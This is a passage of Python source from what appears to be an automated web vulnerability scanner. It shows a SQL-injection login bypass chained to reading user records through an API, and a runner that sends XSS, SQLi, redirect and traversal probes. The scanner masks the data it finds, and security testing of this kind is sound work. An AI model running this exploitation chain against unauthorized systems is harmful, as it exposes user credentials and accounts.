                              "secret", "ssn", "creditcard", "phone", "address", "salt"}
            chain_hits = 0
            for gpath in get_cands[:max_chain_gets]:
                gr = await session.request(
                    origin + gpath, follow=False, headers={
                        "Authorization": f"Bearer {token}", "Accept": "application/json"})
                if gr.status != 200:
                    continue
                gdata = _json_body(gr.body)
                if gdata is None:
                    continue
                rows = _data_rows(gdata)
                if not rows:
                    continue
                keys_found = set()
                for row in rows[:25]:
                    keys_found.update(str(k).lower() for k in row.keys())
                sens = sorted(keys_found & sensitive_keys)
                if not sens or not any(k in keys_found for k in ("email", "password", "passwordhash",
                                                                 "role", "totpsecret", "secret", "ssn")):
                    continue
                sample = {}
                for k in ("email", "username", "role", "totpSecret", "deluxeToken"):
                    if k in rows[0]:
                        val = rows[0][k]
                        sample[k] = _mask_value(val) if k in ("email", "username", "totpSecret", "deluxeToken") else str(val)[:30]
                gproof = (f"Exploit chain:\n"
                          f"1) POST {url} with email={payload!r} -> HTTP {r.status}, admin/auth token issued\n"
                          f"2) GET {origin + gpath} with Authorization: Bearer <redacted JWT> -> HTTP {gr.status}\n"
                          f"3) Response contains {len(rows)} record(s) with fields: "
                          f"{', '.join(sorted(keys_found)[:14])}\n"
                          f"Masked sample: {json.dumps(sample, ensure_ascii=False)[:260]}")
                findings.append(make_finding(
                    origin + gpath, "Broken access control: sensitive user records exposed via API after login bypass",
                    "high", "api_exposure", confidence=0.9,
                    detail={"endpoint": gpath, "records": len(rows), "fields": sorted(keys_found)[:25],
                            "masked_sample": sample, "via": path, "auth_token_withheld": True},
                    proof=gproof,
                    explanation="After the SQL-injection login bypass, a bearer token can read account records "
                                "(including password hashes/tokens/roles) from an API endpoint.",
                    impact="Mass exposure of user accounts and credentials; combined with the login bypass an "
                           "attacker gains full administrative access."))
                chain_hits += 1
                if chain_hits >= 2:
                    break
            return findings
    return findings


# ---------------------------------------------------------------------------
# runner
# ---------------------------------------------------------------------------
async def run_active(session: HttpSession, points: list[Point], forms: list[dict], *,
                     llm_focus: list[dict] | None = None, request_budget: int = 450,
                     time_budget_s: float = 150.0, emit=None) -> tuple[list[dict], dict]:
    import time
    t0 = time.monotonic()
    findings: list[dict] = []
    requests_before = session.requests
    counters = {"points": 0, "xss": 0, "sqli": 0, "redirect": 0, "traversal": 0,
                "login_forms": 0, "csrf": 0, "skipped_budget": 0}

    # LLM focus reorders points so model-proposed targets run first
    focus_keys = set()
    for f in (llm_focus or []):
        if isinstance(f, dict) and f.get("url"):
            focus_keys.add((f.get("url", ""), f.get("param", "")))
            try:
                u = urllib.parse.urlsplit(f["url"])
                focus_keys.add((urllib.parse.urlunsplit((u.scheme, u.netloc, u.path or "/", "", "")),
                                f.get("param", "")))
            except Exception:
                pass
    if focus_keys:
        points = sorted(points, key=lambda p: 0 if any((p.url, k) in focus_keys for k in p.params) or
                        any(u.rstrip("/") == p.url.rstrip("/") for u, _ in focus_keys) else 1)

    budget_exhausted = False

    def _can_go() -> bool:
        nonlocal budget_exhausted
        if session.requests - requests_before >= request_budget or time.monotonic() - t0 > time_budget_s:
            budget_exhausted = True
            return False
        return True

    async def run_point(point: Point) -> None:
        nonlocal budget_exhausted
        if budget_exhausted or not _can_go():
            counters["skipped_budget"] += 1
            return
        counters["points"] += 1
        baseline = await _send(session, point)
        params = [k for k in point.params
                  if not re.search(r"(?i)(csrf|xsrf|authenticity|token|submit|button)", k)][:4]
        # password form: try auth-bypass SQLi once
        if point.has_password():
            if not budget_exhausted and counters["login_forms"] < 2:
                counters["login_forms"] += 1
                try:
                    res = await probe_login_bypass(session, point)
                    if res:
                        findings.extend(res); counters["sqli"] += len(res)
                        return
                except Exception:
                    pass
        for param in params:
            if not _can_go():
                counters["skipped_budget"] += 1
                return
            pname = param.lower()
            # XSS on every input (non-destructive verification)
            try:
                res = await probe_xss(session, point, param)
                if res:
                    findings.extend(res); counters["xss"] += len(res)
            except Exception:
                pass
            # SQL injection: error-based on most; boolean only on plausible names/values/forms
            try:
                res = await probe_sqli(session, point, param, baseline)
                if res:
                    findings.extend(res); counters["sqli"] += len(res)
            except Exception:
                pass
            if _REDIRECT_PARAMS.match(param):
                try:
                    res = await probe_open_redirect(session, point, param)
                    if res:
                        findings.extend(res); counters["redirect"] += len(res)
                except Exception:
                    pass
            if _TRAVERSAL_PARAMS.match(pname):
                try:
                    res = await probe_path_traversal(session, point, param)
                    if res:
                        findings.extend(res); counters["traversal"] += len(res)
                except Exception:
                    pass

    sem = asyncio.Semaphore(4)

    async def guarded(point: Point):
        async with sem:
            await run_point(point)

    await asyncio.gather(*(guarded(p) for p in points), return_exceptions=True)
    try:
        csrf = probe_csrf(CrawlResult(seed="", origin="", forms=forms))
        findings.extend(csrf); counters["csrf"] += len(csrf)
    except Exception:
        pass
    if emit:
        emit("active_done", f"{counters['points']} injection points, "
                            f"{session.requests - requests_before} requests, "
                            f"{len(findings)} findings in {time.monotonic() - t0:.1f}s")
    return findings, counters
